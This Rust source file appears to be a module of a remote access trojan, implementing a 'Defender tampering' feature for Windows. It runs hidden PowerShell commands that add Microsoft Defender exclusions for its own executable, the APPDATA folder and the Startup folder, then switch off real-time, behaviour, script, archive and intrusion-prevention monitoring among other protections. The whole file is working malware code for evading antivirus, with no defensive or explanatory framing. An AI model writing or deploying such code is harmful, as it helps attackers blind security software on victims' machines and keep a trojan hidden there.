use async_trait::async_trait;
use core_crate::error::{RatError, Result};
use core_crate::traits::IDefenderTamperingFeature;
use std::process::Command;

pub struct DefenderTamperingFeature;

impl DefenderTamperingFeature {
    pub fn new() -> Self {
        Self
    }
}

impl Default for DefenderTamperingFeature {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl IDefenderTamperingFeature for DefenderTamperingFeature {
    #[cfg(target_os = "windows")]
    async fn tamper(&self) -> Result<()> {
        let exe_path = std::env::current_exe().map_err(|e| {
            RatError::CommandFailed(format!("Failed to get current executable path: {}", e))
        })?;

        let appdata = std::env::var("APPDATA")
            .map_err(|e| RatError::CommandFailed(format!("Failed to get APPDATA: {}", e)))?;

        let paths_to_exclude = vec![
            exe_path.to_string_lossy().to_string(),
            appdata.clone(),
            format!(r"{}\Microsoft\Windows\Start Menu\Programs\Startup", appdata),
        ];

        for path in paths_to_exclude {
            let _ = tokio::task::spawn_blocking(move || {
                use std::os::windows::process::CommandExt;
                let _ = Command::new("powershell")
                    .args([
                        "-Command",
                        &format!("Add-MpPreference -ExclusionPath '{}'", path),
                    ])
                    .creation_flags(0x08000000) // CREATE_NO_WINDOW
                    .output();
            })
            .await;
        }

        let preferences_to_disable = vec![
            "DisableRealtimeMonitoring",
            "DisableBehaviorMonitoring",
            "DisableBlockAtFirstSeen",
            "DisableIOAVProtection",
            "DisablePrivacyMode",
            "SignatureDisableUpdateOnStartupWithoutEngine",
            "DisableArchiveScanning",
            "DisableIntrusionPreventionSystem",
            "DisableScriptScanning",
        ];

        for pref in preferences_to_disable {
            let pref_name = pref.to_string();
            let _ = tokio::task::spawn_blocking(move || {
                use std::os::windows::process::CommandExt;
                let _ = Command::new("powershell")
                    .args([
                        "-Command",
                        &format!("Set-MpPreference -{} $true", pref_name),
                    ])
                    .creation_flags(0x08000000)
                    .output();
            })
            .await;
        }

        Ok(())
    }

    #[cfg(not(target_os = "windows"))]
    async fn tamper(&self) -> Result<()> {
        Err(RatError::CommandFailed(
            "Defender tampering is only implemented for Windows.".to_string(),
        ))
    }
}
